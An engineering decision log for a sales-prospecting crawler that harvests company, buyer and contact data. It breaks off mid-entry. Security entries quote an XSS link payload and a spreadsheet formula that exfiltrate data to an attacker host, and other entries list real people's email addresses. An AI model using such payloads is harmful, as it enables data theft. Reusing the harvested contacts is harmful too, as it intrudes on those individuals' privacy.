# Decision Record

Material decisions only. Trivial choices belong in code comments.

---

## D-001 — Python for the backend
**Date:** 2026-08-29 · **Status:** accepted (user-selected)

**Context.** The workload is dominated by HTTP acquisition, HTML extraction,
string normalization and fuzzy entity resolution.

**Options.** (a) Python + FastAPI. (b) TypeScript + Fastify — one language
across the stack, and the operator's stronger language.

**Decision.** Python.

**Reasoning.** The domain libraries are materially stronger and battle-tested:
`trafilatura` for boilerplate-free content extraction, `selectolax` for fast
HTML parsing, `rapidfuzz` for the fuzzy scoring at the heart of entity
resolution, `tldextract` for Public Suffix List handling, `dnspython` for the
email waterfall. In TypeScript, most of this would be hand-written — more code,
more defects, in exactly the components where correctness matters most.

**Consequences.** Two languages in the repo (Python backend, TypeScript
frontend). Accepted: the boundary is a REST API, which is a clean seam.

---

## D-002 — Everything runs in Docker
**Date:** 2026-08-29 · **Status:** accepted

**Context.** The dev host has only Python 3.14 with no `pip` and no `ensurepip`;
several needed wheels are not reliably available for 3.14.

**Decision.** All services run in containers on `python:3.12-slim`. Dev uses
bind mounts and `--reload`; containers run as the host UID in dev and as a
non-root `appuser` in the image default.

**Reasoning.** Removes the host Python problem entirely, gives production
parity, and makes the RAM ceiling in spec §7 *enforceable* via compose
`deploy.resources.limits` rather than aspirational.

**Consequences.** Docker is required to develop. Ports shifted to 5434 because
the host already runs two other Postgres containers.

---

## D-003 — PostgreSQL is the only datastore
**Date:** 2026-08-29 · **Status:** accepted

**Context.** The system needs relational data, a graph of organizations, JSON
evidence, full-text/fuzzy search, and a job queue.

**Decision.** One PostgreSQL 17 instance. No Neo4j, no Elasticsearch, no Redis,
no separate object store.

**Reasoning.** The "graph" is shallow and bounded — organization to its domains,
people, identifiers, and a small set of inter-org edges. Recursive CTEs cover
every traversal V1 needs. `pg_trgm` covers fuzzy name matching and operator
search. JSONB covers semi-structured evidence. Each additional datastore would
cost 500 MB–2 GB of the 24 GB ceiling and add an operational failure mode, for
capability V1 does not need (spec §41, §42).

**Consequences.** If evidence volume outgrows one instance, the documented path
is partitioning then object storage for blobs — not a new database.

---

## D-004 — Job queue inside PostgreSQL (`SELECT … FOR UPDATE SKIP LOCKED`)
**Date:** 2026-08-29 · **Status:** accepted

**Context.** EDR-002/EDR-009 need an event-driven pipeline with priority
ordering, delayed retries and crash recovery.

**Options.** (a) Redis + a worker library. (b) RabbitMQ. (c) Postgres queue.

**Decision.** Postgres queue.

**Reasoning.** `SKIP LOCKED` gives atomic multi-consumer claim with priority
ordering natively. Decisively, it lets a job be **enqueued in the same
transaction as the data change that caused it** — so evidence and the follow-up
work it triggers can never diverge. With a broker, that is a distributed
transaction problem solved with an outbox table, which is strictly more code
than just using the table as the queue. Also: zero extra RAM, zero extra
process, one thing to back up.

**Consequences.** Throughput ceiling is roughly thousands of jobs/second, far
above the ~2 jobs/second implied by 50k organizations/month. Revisit only if
measurement shows queue contention.

---

## D-005 — ATS boards are the primary discovery source; registries are not
**Date:** 2026-08-29 · **Status:** accepted

**Context.** ICP is global (US, UK, FR, AU, CH, CA…). The obvious free sources
are government company registries.

**Decision.** Primary discovery = ATS/career boards (Greenhouse, Lever, Ashby,
Workable, SmartRecruiters, Recruitee). Registries are demoted to identity and
buyer enrichment.

**Reasoning.** The platform's output must be **domain-resolvable** organizations.
Registries return legal name, registration number and a postal address — but
almost never a website, so a registry-first pipeline would need a costly
name→domain guessing step with a high false-positive rate, and false domain
attribution poisons entity resolution. ATS boards return the organization, its
domain (the board is on or links to it), a hiring signal (a buying trigger),
size hints and tech stack — free, structured, global, in one request.

Registries remain extremely valuable for what they *are* good at: strong
identifiers for entity resolution, and **free officer/director data**
(Companies House officers, SEC EDGAR, BODACC dirigeants) which is Tier-1 buyer
data at zero cost.

**Consequences.** Slice 1 targets an ATS adapter. Registry adapters land later
and attach to organizations discovered by ATS, rather than creating them.

---

## D-006 — VARCHAR + CHECK instead of native PostgreSQL ENUM
**Date:** 2026-08-29 · **Status:** accepted

**Decision.** All controlled vocabularies use `Enum(..., native_enum=False)`.

**Reasoning.** The vocabularies (source kinds, job types, statuses) will grow as
adapters are added. Altering a native enum requires a migration that cannot run
inside a transaction; a CHECK constraint is an ordinary transactional DDL.

**Consequences.** Slightly larger on-disk representation. Irrelevant at this
scale.

---

## D-007 — Merges are soft, logged, and reversible
**Date:** 2026-08-29 · **Status:** accepted

**Context.** Spec §23: a false merge is a serious defect, worse than an
unresolved duplicate.

**Decision.** A merge sets the loser to `status = merged` with `merged_into_id`
pointing at the survivor, and writes a `merge_decisions` row recording the
score and every rule that fired. Rejections and borderline cases are logged
too. No row is ever deleted by entity resolution.

**Reasoning.** Provenance must survive the merge, and a merge decided by a rule
set that later proves wrong must be undoable without re-crawling. Logging the
near-misses is what makes threshold tuning possible with evidence instead of
guesswork.

**Consequences.** Queries over live organizations must filter
`status <> 'merged'`. Enforced in the repository layer, not left to callers.

---

## D-008 — Synchronous workers, not async
**Date:** 2026-08-29 · **Status:** accepted

**Context.** The fetcher and workers could be written on `asyncio` with
`httpx.AsyncClient` and an async database driver.

**Decision.** Synchronous code throughout, with a bounded worker thread pool.

**Reasoning.** Throughput here is bounded by *politeness*, not concurrency: at
one request per host per 1.5 s, the 50k organizations/month target is roughly
two jobs per second. Async would buy headroom this workload will never use,
while making the parts that actually matter — transaction boundaries,
idempotency, "did this evidence row and its follow-up job commit together?" —
materially harder to reason about. Sync SQLAlchemy is also the mature path.

**Consequences.** Concurrency comes from `WORKER_CONCURRENCY` threads and
worker replicas. If measurement ever shows the thread pool is the bottleneck
rather than politeness, revisit — the queue already supports many consumers.

---

## D-009 — Connections are pinned to a validated IP address
**Date:** 2026-08-29 · **Status:** accepted

**Context.** Validating a URL and then letting the HTTP client re-resolve the
hostname leaves a check-to-connect window in which a short-TTL DNS record can
flip to 127.0.0.1 (DNS rebinding).

**Decision.** `assert_safe_url` resolves the name, requires *every* returned
address to be publicly routable, and returns one pinned IP. The fetcher
connects to that IP while presenting the real hostname via the `Host` header
and the `sni_hostname` extension, so TLS SNI and certificate verification still
run against the true hostname.

**Reasoning.** Without pinning the SSRF check is advisory. Requiring all
resolved addresses to be public (rather than accepting the first safe one) is
what closes the split-horizon variant.

**Consequences.** Requests respx sees carry an IP in the URL, so tests match on
the `Host` header — which incidentally asserts pinning is in effect. Verified
against real TLS servers in `tests/integration/test_http_network.py`.

---

## D-010 — Domains are inferred from posting content, then verified
**Date:** 2026-08-29 · **Status:** accepted

**Context.** D-005 made ATS boards the primary discovery source, but the
Greenhouse API returns no website field. Without a domain, a discovered
organization cannot become a prospect.

**Investigation.** Probing the live API showed that posting bodies routinely
link to the company's own domain — candidate privacy notices, legal pages,
product pages — alongside boilerplate links to compliance and ATS domains.

**Decision.** Rank candidate domains by how many *distinct postings* link them,
with a smaller bonus for resembling the company name, after filtering a
blocklist of ATS, social, government and shared-hosting domains. The winner is
proposed, not asserted; a later step verifies it over HTTP and only then does
it become the organization's domain.

**Reasoning.** Counting distinct documents rather than raw occurrences stops a
single posting that links its privacy policy six times from outranking a domain
that appears once in each of six postings. Name affinity is a tiebreaker rather
than a requirement, because plenty of real companies have a domain that shares
no letters with their legal name — making it a requirement would silently drop
them.

**Consequences.** Verified live: Figma resolves to `figma.com` at weight 1.0
with `greenhouse.io` and `eeoc.gov` correctly excluded. Companies whose
postings link nothing of their own stay domain-unresolved and are picked up
later by certificate-transparency and Common Crawl sources rather than guessed.

---

## D-011 — ICP ceiling: at most 200 employees
**Date:** 2026-08-29 · **Status:** accepted (user-specified)

**Decision.** An organization with more than 200 employees is out of ICP and is
rejected outright, not merely scored low.

**Consequence that matters.** Headcount is now the ICP's *hard* criterion, and
the pipeline does not currently observe it. ATS boards give open-role counts,
not headcount, so scoring falls back to a proxy: a company at the ceiling
rarely posts more than ~25 roles at once.

The proxy is weak in both directions — a 2,500-person company in a quiet
quarter can post fifteen roles, and a fast-growing 150-person company can post
thirty. It is therefore treated as a stopgap: an unverified headcount also
costs score, so records where the gating criterion is unknown rank below ones
where it is known. That discount is what will push headcount extraction up the
work queue rather than leaving it comfortably deferred.

**Measured effect.** Against a seed of thirteen well-known Greenhouse boards,
twelve were rejected on size. That is the correct outcome and it exposes a
sourcing problem, not a scoring one: boards of large, famous companies are the
wrong discovery surface for an SMB ICP.

---

## D-012 — A domain the page does not corroborate cannot represent the company
**Date:** 2026-08-29 · **Status:** accepted

**Context.** Domain candidates are inferred from links in job postings. A
candidate can resolve perfectly and still belong to someone else.

**Observed live.** Robinhood's postings linked `cerulli.com` (a research vendor)
in every posting while `robinhood.com` was bot-blocked, so the vendor domain
verified cleanly and took the primary slot — attributing another company's
website to Robinhood. Asana's postings linked `gem.com` (their recruiting CRM)
more often than `asana.com`.

**Decision.** A verified domain must also be *corroborated* — every significant
token of the company name appearing in the page title or body — before it can
become the organization's primary domain or satisfy the ICP domain gate.
Confidence bands: 0.9 corroborated, 0.7 DNS-confirmed exact name match,
0.5 responded but unconfirmed. Promotion requires 0.7.

**Reasoning.** Leaving a company domain-unresolved is a visible gap someone can
fix. Attaching the wrong domain is invisible, propagates into entity resolution
(domains are among the strongest merge signals), and exports as fact.

---

## D-013 — A blocked host is not a missing host
**Date:** 2026-08-29 · **Status:** accepted

**Context.** `robinhood.com` and `doctolib.com` returned 403 to the crawler.
Treated as unreachable, both companies ended up with no domain at all.

**Decision.** Distinguish refusal (401/403/429) from non-existence (DNS or
connection failure). When every HTTP probe was *refused*, DNS resolves, and the
domain label exactly matches the normalised company name, the domain is
accepted at 0.7 confidence with the reasoning recorded as evidence.

**Reasoning.** Bot protection is ubiquitous on real company sites; equating it
with "does not exist" would silently discard a large share of genuine prospects
at scale. The bar is high precisely because nothing has actually seen the page.

---

## D-014 — The operator token never reaches the browser
**Date:** 2026-08-29 · **Status:** accepted

**Decision.** The UI calls only same-origin `/api/*`. The dev server proxies to
the API and attaches the bearer token server-side; in production a reverse
proxy does the same. There is no login form and no token in browser storage.

**Reasoning.** A token in `localStorage` is readable by any XSS in any frontend
dependency, and this database is contact data. Keeping it server-side removes
that class of failure rather than mitigating it. The UI code is identical in
both environments because it only ever calls relative paths.

---

## D-015 — Phone numbers via libphonenumber, never a hand-written regex
**Date:** 2026-08-30 · **Status:** accepted

**Context.** The ICP spans twenty countries, each with its own grouping
conventions. A first attempt used a regex.

**What went wrong with the regex.** It missed the two-digit grouping used
across France, Germany and Switzerland ("01 42 68 53 00") while simultaneously
over-matching across element boundaries — "+44 20 7946 0958" followed by
"12 Bahnhofstrasse" was captured as one candidate, which then failed validation
and was silently dropped.

**Decision.** Use Google's libphonenumber (`phonenumbers`, Apache-2.0) via its
`PhoneNumberMatcher`, scanning **per element** rather than over the flattened
page, and accepting only numbers it validates.

**Also required.** Company registration numbers, VAT numbers and IBANs share
the shape of phone numbers and sit beside them in footers — a UK registration
number parsed as a valid French landline. A context guard rejects those
outright.

**Consequences.** A number that will not validate for a plausible region is
discarded rather than stored in whatever shape it was found. An invalid number
in a contact field is worse than an empty one, because it looks actionable.

---

## D-016 — Indexes and defaults must be declared on the models
**Date:** 2026-08-30 · **Status:** accepted

**Incident.** Three `pg_trgm` indexes were created in raw migration SQL. Alembic
compares models against the database, so indexes it cannot see in the metadata
looked surplus — and the next autogenerated migration dropped all three,
removing the index support entity resolution depends on. The same migration
also rewrote `evidence.created_at`'s default: the model declared
`server_default="now()"` as a plain string, which SQLAlchemy renders as a
quoted **literal**, freezing the migration's own clock into the column so every
row inserted without an explicit timestamp received the same fabricated one.

**Decision.** Every index is declared in `__table_args__`, including
PostgreSQL-specific ones via `postgresql_using` / `postgresql_ops`. Every
expression default uses `func.now()`, never a string.

**Guard.** `tests/integration/test_schema_drift.py` fails if `alembic check`
finds any difference, if a trigram index is missing, or if a timestamp default
is a frozen literal. Both failure modes are now tests rather than silent
production defects.

---

## D-017 — Contact details ride along with buyer discovery
**Date:** 2026-08-30 · **Status:** accepted

**Decision.** Phone numbers, postal addresses and general mailboxes are
extracted from the pages buyer discovery already fetches, plus at most one
dedicated contact page.

**Reasoning.** A buyer with no way to reach them is not a prospect, but contact
details do not justify their own crawl: a homepage footer and a team page
routinely carry the switchboard number, so the marginal cost is one extra fetch
per organization rather than a second pass over the whole database.

**Export behaviour.** A buyer with no direct line inherits the company number,
and the export records which of the two it is in a `phone_source` column —
reaching a switchboard is useful, and pretending it is a direct line is not.

---

## D-018 — The prospect is the product; the organization is context
**Date:** 2026-08-30 · **Status:** accepted (corrective)

**What went wrong.** The pipeline was built as `source → organization → done`,
with buyer discovery added afterwards as *enrichment*. Every layer inherited
that shape: no prospect entity, no prospect endpoint, a "Prospects" UI page
listing companies, source metrics counting organizations, and an export that
assembled a prospect at serialisation time from a join that usually produced
nothing. A live run over 13 real companies produced 14 buyers and **zero** with
contact data — the platform's output unit did not exist in the database.

**Decision.** A first-class `Prospect`: a person, their role, their
organization, a contact path, and the evidence behind each. Buyer discovery and
contact acquisition are core acquisition stages, not enrichment. Everything
downstream — API, UI, export, source metrics — is person-first.

**Consequences.** Success is measured in accepted prospects, not organizations
discovered. `ACTIVE` on an organization now means "has produced someone an
operator can act on", and only `prospect.evaluate` may grant it.

---

## D-019 — Company size selects a buyer strategy; it is not a gate
**Date:** 2026-08-30 · **Status:** accepted (corrective, supersedes D-011)

**What went wrong.** Spec §25 defines a *buyer-collection policy* per size band
— how many buyers to collect and of which tiers. That was implemented as an
**ICP rejection gate** at 200 employees, with an open-roles proxy rejecting
companies whose headcount was unknown. It eliminated 12 of 13 real companies
before buyer discovery could run. Worse, buyer discovery then ran anyway on a
manual re-queue and marked rejected organizations `active`, leaving the
database contradicting its own scoring.

**Decision.** `max_employee_count` defaults to `None`. Size names a band, the
band selects a buyer strategy, and every band — including 201–1000 and 1000+ —
is in scope with narrower, ICP-relevant targets. Size still influences
*ranking*. An explicit ceiling remains available for operators who want one,
and its open-roles proxy is opt-in rather than automatic, because guessing a
company over the limit from its job-board size is what caused the original
damage.

**Measured effect.** Re-scoring the same 13 companies: 12 rejections became 10
qualified.

---

## D-020 — Acquisition and validation are separate axes
**Date:** 2026-08-30 · **Status:** accepted

**Context.** An address may be *observed* on a page or *inferred* from a
learned pattern, and independently may or may not survive DNS checks. The first
implementation carried only `origin`, and status mixed the two ideas.

**Decision.** `acquisition_method` (observed / structured / pattern_inferred /
provided) is stored and surfaced separately from `status` (deliverability).
Acceptance weights the two independently: an inferred address that passes every
check is capped well below an observed one, and an inferred address on a
catch-all domain is too weak to ship at all — neither the address nor the
acceptance was ever observed.

**Reasoning.** Presenting an inference as an observation is the specific
overclaim that makes bought contact lists worthless. The UI marks it on the row,
not behind a click.

---

## D-021 — Buyer relevance, not seniority alone
**Date:** 2026-08-30 · **Status:** accepted

**Decision.** Buyers are ranked by tier × function fit against the ICP's target
functions, with the mismatch penalty scaled to what the role actually owns: a
founder runs the company (small penalty), a C-level executive runs one function
(moderate), a functional head runs one function (large).

**Reasoning.** Ranking on seniority alone puts a Chief Legal Officer above the
Head of Marketing for a marketing tool. Treating Tier 1 and Tier 2 identically
— which the first version did — ranked the entire C-suite above every
functional owner regardless of fit.

---

## D-022 — Operator domain lists are a first-class source
**Date:** 2026-08-30 · **Status:** accepted

**Context.** Signal-driven discovery finds companies the platform did not know
about. Operators frequently already have a target list.

**Decision.** A `web.domain_list` adapter runs supplied domains through the
identical pipeline. A supplied domain is a *lead*, not a fact: the domain still
verifies, the organization still passes ICP, buyers are still found and
evidenced, and the operator-supplied name is recorded at inference-level
confidence so anything read from the site outranks it.

**Reasoning.** It costs one thin adapter, and it is the shortest path to
measuring prospect yield on companies that actually publish contactable
buyers — which is the metric that matters (§10).

---

## D-023 — Untrusted URLs are validated at ingest and again at render
**Date:** 2026-08-30 · **Status:** accepted (security review finding)

**The vulnerability.** LinkedIn profile URLs were accepted from crawled pages
on a substring test — `"linkedin.com/in/" in href`. A page the crawler visits
could therefore supply
`javascript:fetch('/api/export/prospects.csv')…//linkedin.com/in/jane`, which
was stored and later rendered as an `href` in the operator UI. React does not
block `javascript:` URLs; it warns in development and sets the attribute
anyway.

**Why it was serious.** D-014 keeps the operator token server-side, which
defeats token theft — but the dev-server proxy attaches that token to every
`/api` request from the UI origin. A script executing on that origin is
therefore *fully authenticated without ever seeing the token*, and one click on
a poisoned provenance link would have exfiltrated the entire contact database.
The design that protects the token also amplifies any script that runs beside
it.

**Decision.** Two independent checks. At ingest, the URL is canonicalised
(which rejects every non-HTTP scheme) and its registrable domain compared
properly rather than by substring. At render, `safeHref`/`safeMailto`/`safeTel`
return `undefined` for anything not matching an http(s) literal prefix, and
every data-derived `href` goes through them.

**Reasoning.** Ingest validation alone would leave rows already in the database
dangerous, and future extractors would each have to remember. A guard at the
point where a value becomes a navigation cannot be forgotten by a new caller.

---

## D-024 — Exported cells are neutralised against spreadsheet formulas
**Date:** 2026-08-30 · **Status:** accepted (security review finding)

**Context.** Every string in the CSV export — name, title, company, industry,
address — was parsed off a page an attacker can author. `csv.writer` quotes but
does not neutralise, so `=WEBSERVICE("https://attacker.example/?"&B2)` in a job
title executes when the operator opens the file.

**Decision.** Any cell beginning `=`, `+`, `-`, `@`, tab or carriage return is
prefixed with an apostrophe.

**Reasoning.** The payload executes in the operator's desktop spreadsheet, not
in this application, so no amount of server-side hardening reaches it — the
export itself is the boundary. The apostrophe is hidden by Excel and
LibreOffice, so the value still reads correctly to a human.

---

## D-025 — An empty API token is misconfiguration, never consent
**Date:** 2026-08-30 · **Status:** accepted (security review finding)

**The vulnerability.** `require_token` returned successfully when `API_TOKEN`
was empty and `APP_ENV` was anything other than `production` — and
`development` is the default. A half-finished token rotation would have left
the entire PII database, the CSV export and the control endpoints served to any
unauthenticated caller, with one log line as the only signal.

**Decision.** Startup and the request path both fail closed in every
environment. Unauthenticated access requires `ALLOW_UNAUTHENTICATED=true`,
which is explicit, documented and greppable.

**Reasoning.** "Development" is a label, not a property of the data. A local
instance holding real contact data is a real breach, and the safe branch should
never be the one that requires remembering to opt in.

---

## D-026 — Contact acquisition is a waterfall ordered by evidence strength
**Date:** 2026-08-31 · **Status:** accepted

**What the measurement said.** Diagnosing 26 unreachable buyers gave:
`company_mailbox_only` 50%, `no_address_on_fetched_pages` 38%,
`site_barely_crawled` 12% — and **nothing** in the pattern-inference
categories, because there were not enough observed personal addresses to learn
a pattern from. Probing the companies directly settled it: thoughtbot, PostHog,
Plausible and Clearleft publish no personal address anywhere on their own sites
— not on team pages, about pages, author pages or contact pages.

So "crawl the company site harder" is not the answer. The data is not there.

**What is there.** A company's per-person page links to the person's own site,
and people publish an address on their own site because they want to be
reached. `clearleft.com/about/team/jeremy-keith` → `adactio.com` →
`jeremy@adactio.com`.

**Decision.** Four strategies, ordered by evidence strength rather than
convenience, stopping as soon as a sufficiently strong contact exists:

| Strategy | Requests | Ceiling |
|---|---|---|
| stored pages (re-read what we already hold) | 0 | 0.90 |
| the company's own page about this person | ≤2 | 0.90 |
| the person's own site, linked from that page | ≤3 | 0.85 |
| the organization's observed address pattern | 0 | 0.50 |

The ordering encodes one principle: **prefer a channel the person published in
order to be contacted.** An address on someone's own contact page is both more
defensible and likelier to be answered than one reconstructed from a pattern,
and the confidence ceilings mean an inference can never outrank an observation
however well it validates.

Every strategy reaches the network only through the platform's guarded fetcher,
so the SSRF guard, robots handling and per-host politeness apply here exactly
as everywhere else and a strategy cannot opt out.

**Measured effect.** Accepted prospects 1 → 4, all `deliverable`, each carrying
the route that produced it. The remaining gap re-measured as 44%
`no_address_on_fetched_pages`, 35% `company_mailbox_only`.

**A bug worth recording.** The person-page strategy first broke out of its
template loop only when it found an *address*. For a person whose page has no
address but does link their site, it spent the entire budget proving six other
URL templates return 404, and the personal-site strategy never ran. Jeremy
Keith was found on the first request and still produced nothing. It now stops
at the first page that resolves, because a company uses one URL convention and
the page's value is the link, not only the address.

---

## D-027 — A consumer mailbox is a weaker professional contact
**Date:** 2026-08-31 · **Status:** accepted

**Decision.** An address on a free provider found on someone's own
professional site is kept, but its confidence is discounted 25%.

**Reasoning.** It is a real way to reach the person — they published it — but
it is not a work address: likelier to be filtered, likelier to be shared, and
it says less about their role. Discarding it would lose a genuine contact;
ranking it level with a company address would overstate it.

---

## D-028 — A diagnostic must promise only what the pipeline will do
**Date:** 2026-08-31 · **Status:** accepted

**Context.** The contact-gap diagnostic classified a buyer as
`pattern_known_not_applied` using its own threshold, while the strategy
required two agreeing observations before applying a pattern. The diagnostic
was recommending a remedy that would not fire.

**Decision.** The diagnostic reads its thresholds from the strategy class.

**Reasoning.** A diagnostic that promises work the pipeline declines to do is
worse than none: it sends effort at a gap that is already closed as far as the
system is concerned, and it erodes trust in every other row of the report.

---

## D-029 — A scheduling link is a contact channel
**Date:** 2026-08-31 · **Status:** accepted

**Context.** Several qualified buyers work at companies that publish no
personal address anywhere. Their own pages, however, link a booking service.

**Decision.** A scheduling link found on a person's own page is stored as a
contact path and can satisfy an accepted prospect's reachability, at the same
confidence as a direct phone number (0.6) — below an observed address, above a
company switchboard.

**Reasoning.** The person published it *specifically to be contacted*, which is
the same test every other strategy is ordered by. It is a narrower channel — no
message can be sent to it — so it does not rank with an address, but for buyers
whose companies publish nothing it is the only channel that exists, and
recording it beats recording nothing.

**Consequence.** The prospect reachability CHECK constraint had to change, and
that exposed the next decision.

---

## D-030 — CHECK constraints need their own drift guard
**Date:** 2026-08-31 · **Status:** accepted

**Incident.** Adding `booking_url` to the reachability rule changed the model
and left the database untouched: `alembic check` reported no difference,
because autogenerate does not compare CHECK constraints at all. A prospect
reachable only by a scheduling link would have failed at insert, in production,
with the model insisting it was valid.

`op.drop_constraint` then compounded it — the metadata naming convention is
applied to the name passed in, so a fully-qualified name came back doubled as
`ck_prospects_ck_prospects_…`. Constraint changes are written as raw SQL.

**Decision.** `test_schema_drift.py` asserts that named CHECK constraints
contain the fragments the models require. D-016 caught indexes and defaults;
this closes the third thing autogenerate silently ignores.

---

## D-031 — "Nothing public exists" is a finding, not a pending task
**Date:** 2026-08-31 · **Status:** accepted

**Decision.** When every free strategy has run against a buyer and found
nothing, the diagnostic reports `no_public_contact` rather than leaving them
indistinguishable from someone never attempted.

**Reasoning.** Dropbox's eight C-suite officers are not a backlog item. Their
employer publishes one press address and nothing else, and no amount of
re-running changes that. Reporting them as "no address on fetched pages"
invites the pipeline to spend budget proving the same absence forever, and
hides the real question, which is whether a different *kind* of source is
needed rather than more crawling of the same kind.


## D-032 — The canonicaliser does not rewrite the path

**Decision.** `canonical_url` normalises scheme, host, port, tracking parameters
and query order. It leaves the path exactly as given, including a trailing
slash.

**Why.** It used to strip the trailing slash, which deduplicates slightly
better: `/company` and `/company/` are usually one page. The cost was
discovered on live data. `scandit.com` answers `/company` with a 308 back to
`/company/`; every hop we re-stripped the slash the server had just restored,
so the two never converged and the fetch died on "exceeded 5 redirects". The
whole host was unreachable, and the failure looked like the site blocking us.
One page occasionally stored under two URLs is far cheaper than losing hosts,
and the path is the server's namespace to define, not ours.

**Consequence.** Re-running discovery over the existing qualified organizations
recovered 37 pages and 5 buyers that had never been reachable.

## D-033 — A redirect cycle is named, and costs one hop

**Decision.** Following a redirect to a URL already seen in the chain raises
immediately with the two URLs, rather than continuing until the hop limit.

**Why.** A cycle cannot resolve, so the remaining hops are requests against a
host that has done nothing wrong — the shape a rate limiter reads as hammering.
"exceeded 5 redirects" also points the operator at the site, when in the case
that prompted this the cause was entirely local (D-032).

## D-034 — Exhaustion outranks what we happen to hold

**Decision.** When every free strategy has run and found nothing, a buyer is
diagnosed `no_public_contact` even if the company publishes a role mailbox.
The mailbox is reported in the detail line rather than as the gap.

**Why.** The gap exists to answer one question: would more work help? A company
mailbox does not become a personal contact by trying again, so classifying
those buyers as `company_mailbox_only` — remedy "look for person-level
addresses elsewhere" — described an open task that had already been closed.

**Guard against the obvious objection.** `no_public_contact` reaching 96% of
buyers is convenient enough to be suspicious, so the claim was audited against
the stored bytes rather than trusted: every fetched page of every qualified
organization was re-scanned for anything address-shaped that never reached the
`emails` table. Nine candidates surfaced and all nine were correctly excluded —
a Mastodon handle (`bocoup@fosstodon.org`), retina image filenames
(`construction-hero@2x.jpg`), documentation placeholders (`jane.diaz@stripe.com`,
`name@company.com`), and two role mailboxes. No real personal address had been
dropped. The finding is a measurement, not a label.

## D-035 — Four source roles, classified independently

**Decision.** A source is graded separately in each of four roles, and may be
strong in one and useless in another:

| Role | Produces |
|---|---|
| organization source | the company |
| buyer source | the named person and their authority |
| **identity-expansion source** | a public web surface belonging to that exact person |
| contact source | the contact detail itself |

Provenance is kept per edge, not per prospect.

**Why.** Grading a source as one thing lost real value twice. ATS boards were
called a failure — 13 organizations, 12 buyers, 0 accepted — when they are a
perfectly good organization source that is merely useless for contacts. The
statutory imprint was piloted as a contact source, measured 0 of 10, and would
have been discarded despite being the strongest **buyer** source we have: 22
named Tier-1 officers from 10 pages, one request each, with legal provenance.

Both are kept, each in the role it earned.

## D-036 — The contact predictor is a person-level *surface*, not self-publication

**Decision.** The system looks for **any public, person-level contact surface**
associated with a known buyer. It does not assume the person owns or authored it.

**Why this replaces the earlier framing.** After the imprint pilot the working
theory was "the individual publishes a way to be reached on their own web
presence". Our own five accepted prospects contradict it — they arrived through
five *different* surfaces, and two are not the person's own property at all:

| Person | Surface | Whose property? |
|---|---|---|
| Jeremy Keith | personal domain `adactio.com` | his |
| Chris How | free provider, from a personal site | his |
| Richard Rutter | booking link | his |
| Jason Fried | sibling company domain `basecamp.com` | a company's |
| Louise Ash | employer domain `clearleft.com` | her employer's |

Three of five happen to be self-published, which is what made the narrower
theory look supported. Building around it would have excluded two of the five
cases the system has actually solved.

**Consequence.** The acquisition graph gains an explicit stage:

```
organization → buyer → public identity surface → contact → prospect
```

A buyer may have zero, one or many surfaces. They are ranked, tried cheapest
first, and the search stops as soon as the evidence is sufficient — the same
shape as the existing contact waterfall, one level up.

## D-037 — Completeness, contactability and confidence are three answers

**Decision.** A prospect carries three independent readings, and no view of the
system may reduce them to one:

| Question | Answer |
|---|---|
| How much do we know? | field coverage |
| How directly can we reach *this person*? | `contactability` |
| How well supported is each field? | per-field state and confidence |

**Why.** The platform reported "does this buyer have a contact?" and a single
number hid everything. A buyer with a company mailbox, a switchboard, a postal
address and a full role evidence trail scored identically to one about whom
nothing is known — sixty records collapsed into one bucket, of which fifty-six
were materially useful and four were empty.

**Consequence.** `Contactability` is a column on the prospect, separate from
`status`, and `ProspectStatus.COMPANY_CONTACT_ONLY` splits the old
`missing_contact`. `accepted` is untouched: it stood at six before the split and
six after, because the split only divides records that already failed
reachability. The six-state reporting view is *derived* from the two axes rather
than replacing `accepted`, which the export, the metrics and the UI depend on.

## D-038 — Measure a field before building an extractor for it

**Decision.** Before writing an extractor, measure what the target field can
actually yield from stored evidence. Two candidates were killed this way.

**Company size from page text** matched 7% of organizations and *every match was
wrong*: "30,000+ employees" was Staffbase's customer count and "200,000 people"
was Redgate's user base. A confident wrong headcount is worse than an empty
field, because the ICP is size-scoped and the error is invisible.

**Industry from meta tags** is present on 89% of organizations and is marketing
copy, not a classification — "Try Jimdo, the all-in-one small business solution"
is a description. It is stored as `description`, which is what it is, and
`industry` stays empty until something actually classifies.

**Why this is a decision and not a note.** Both would have looked like progress:
coverage numbers would have risen, the dashboard would have filled in, and the
data would have been wrong in a way nothing downstream could detect.

## D-039 — Identity requires a full name and a reason

**Decision.** A public web surface is attributed to a person only when the
attribution can state *why*, recorded in `matched_on`. Proximity counts only on
the employer's own page about that person, or when the domain itself carries the
name. A surname alone is never a search term.

**Why.** The first backfill produced ninety-nine surfaces and most were false.
Chris How's surname is an ordinary English word, so matching it
case-insensitively hit every "how" on a links page and attached twenty-one
domains to him — including Jeremy Keith's `adactio.com` and Richard Rutter's
`clagnut.com`. Attaching a real person's website to a different real person
produces a record that looks complete, exports cleanly, and is wrong.

After the fix: three surfaces, no false attributions.

**A second defect, in the opposite direction.** Tightening precision exposed
that documents were read largest-first, so Jeremy Keith's bio — the one page
linking `adactio.com` — never made the top twelve of Clearleft's thirty-one
stored pages, and the strongest surface in the corpus was invisible. Person
pages are read first.

## D-040 — What the independent review found

An independent review of the full branch produced fifteen findings. Eleven were
verified against the running system and fixed; one did not reproduce and was
rejected; the rest are recorded below as known.

**Two were regressions introduced by the completeness phase itself.** Adding
`industry` and `company_email` to the prospect summary schema collided with the
same keywords passed explicitly to the detail constructor, so every request for
a prospect's detail returned 500 — and no test touched that endpoint. The new
contact-queue page fetched `/contact-queue` while every other page uses
`/api/...`; the dev server answers unknown paths with `index.html` at 200, so
the failure surfaced as a page that never rendered a row rather than as an
error.

**The rest were older and quieter.**

*A city name outranked a stated country.* The gazetteer holds one country per
city name, and cities repeat: `"Cambridge, MA, United States"` resolved to GB,
`"Geelong, Victoria, Australia"` to CA. The value is written at 0.9 confidence
and then scored, gated and exported on. An explicit country now wins, and a
subdivision code anywhere in the label makes the gazetteer untrustworthy for it —
"Birmingham, AL" returns nothing rather than England.

*A role mailbox could become a personal contact.* `marketing@` scores 0.6
against "Mark Chen" on the substring rule, which reached 0.76 — over the
sufficiency threshold — so the waterfall stopped and no later strategy ever ran
for him. This is the `company mailbox → person email` promotion the product
forbids, arriving through arithmetic rather than intent.

*Regional titles were deleted as testimonial credits.* "VP Marketing, EMEA",
"CTO, Europe" and "Head of Sales, APAC" were all dropped. The comma heuristic
never consulted the region vocabulary sitting twenty lines above it, which
`names_a_different_employer` does consult.

*The prospect's phone fell back to the organization's.* A shared switchboard
appeared in the person's phone column, and every reader presented it as a direct
line.

*Deduplicated evidence kept its first payload.* The contact search records
"0 candidate(s)" as its value and which strategies ran in the payload, so a
later run that tried more strategies was recorded as though it had not — and the
